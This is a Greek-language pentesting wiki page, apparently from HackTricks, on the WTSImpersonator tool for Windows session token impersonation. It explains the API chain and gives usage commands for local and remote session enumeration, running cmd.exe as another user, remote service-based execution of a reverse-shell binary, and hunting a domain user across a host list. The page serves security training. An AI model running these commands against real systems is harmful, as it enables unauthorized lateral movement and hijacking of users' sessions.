# <span class="translation-source-anchor" id="wts-impersonator"></span>Πλαστοπροσωπία WTS

{{#include ../../banners/hacktricks-training.md}}

Το **WTSImpersonator**, από τον Omri Baso, χρησιμοποιεί τα API των Windows Terminal Services που εκτίθενται μέσω του επώνυμου σωλήνα RPC `\\pipe\LSM_API_service`, για να απαριθμήσει τις συνδεδεμένες συνεδρίες και να ξεκινήσει μια διεργασία με το διακριτικό ενός επιλεγμένου χρήστη. Υποστηρίζει τοπική απαρίθμηση και εκτέλεση, καθώς και απομακρυσμένες ροές εργασίας μέσω υπηρεσίας.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="core-functionality"></span>Βασική λειτουργικότητα

Η τοπική ροή εκτέλεσής του χρησιμοποιεί την ακόλουθη ακολουθία API:<sup>[[1]](#references)[[2]](#references)</sup>

```text
WTSEnumerateSessionsA → WTSQuerySessionInformationA → WTSQueryUserToken → CreateProcessAsUserW
```

## <span class="translation-source-anchor" id="modules-and-usage"></span>Λειτουργικές μονάδες και χρήση

- **Απαρίθμηση χρηστών:** Το εργαλείο μπορεί να απαριθμήσει συνεδρίες στον τοπικό ή σε απομακρυσμένο υπολογιστή.

  - Locally:
    ```bash
    .\WTSImpersonator.exe -m enum
    ```
  - Για απομακρυσμένη χρήση, καθορίστε μια διεύθυνση IP ή ένα όνομα κεντρικού υπολογιστή:
    ```bash
    .\WTSImpersonator.exe -m enum -s 192.168.40.131
    ```

- **Εκτέλεση εντολών:** Οι λειτουργικές μονάδες `exec` και `exec-remote` χρειάζονται περιβάλλον υπηρεσίας. Η Microsoft αναφέρει ότι η `WTSQueryUserToken` απαιτεί από τον καλούντα να εκτελείται ως `LocalSystem` με το δικαίωμα `SE_TCB_NAME`.<sup>[[2]](#references)</sup>

  - Τοπική εκτέλεση εντολών:
    ```bash
    .\WTSImpersonator.exe -m exec -s 3 -c C:\Windows\System32\cmd.exe
    ```
  - Το PsExec μπορεί να εκκινήσει μια γραμμή εντολών `LocalSystem` για δοκιμές:
    ```bash
    .\PsExec64.exe -accepteula -s cmd.exe
    ```

- **Απομακρυσμένη εκτέλεση εντολών:** Η απομακρυσμένη λειτουργία δημιουργεί μια υπηρεσία στον υπολογιστή-στόχο, με ροή εργασίας παρόμοια με του PsExec, και επομένως απαιτεί δικαιώματα εγκατάστασης και εκκίνησης της υπηρεσίας.<sup>[[1]](#references)</sup>

  - Example:
    ```bash
    .\WTSImpersonator.exe -m exec-remote -s 192.168.40.129 -c .\SimpleReverseShellExample.exe -sp .\WTSService.exe -id 2
    ```

- **Εντοπισμός χρηστών:** Η λειτουργική μονάδα `user-hunter` αναζητά σε μια λίστα υπολογιστών τη συνεδρία ενός συγκεκριμένου χρήστη και επιχειρεί να εκτελέσει το παρεχόμενο πρόγραμμα σε αυτό το περιβάλλον.<sup>[[1]](#references)</sup>
  - Παράδειγμα χρήσης:
    ```bash
    .\WTSImpersonator.exe -m user-hunter -uh DOMAIN/USER -ipl .\IPsList.txt -c .\ExeToExecute.exe -sp .\WTServiceBinary.exe
    ```

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [OmriBaso/WTSImpersonator](https://github.com/OmriBaso/WTSImpersonator)
- [2] [Microsoft: συνάρτηση `WTSQueryUserToken`](https://learn.microsoft.com/en-us/windows/win32/api/wtsapi32/nf-wtsapi32-wtsqueryusertoken)

{{#include ../../banners/hacktricks-training.md}}
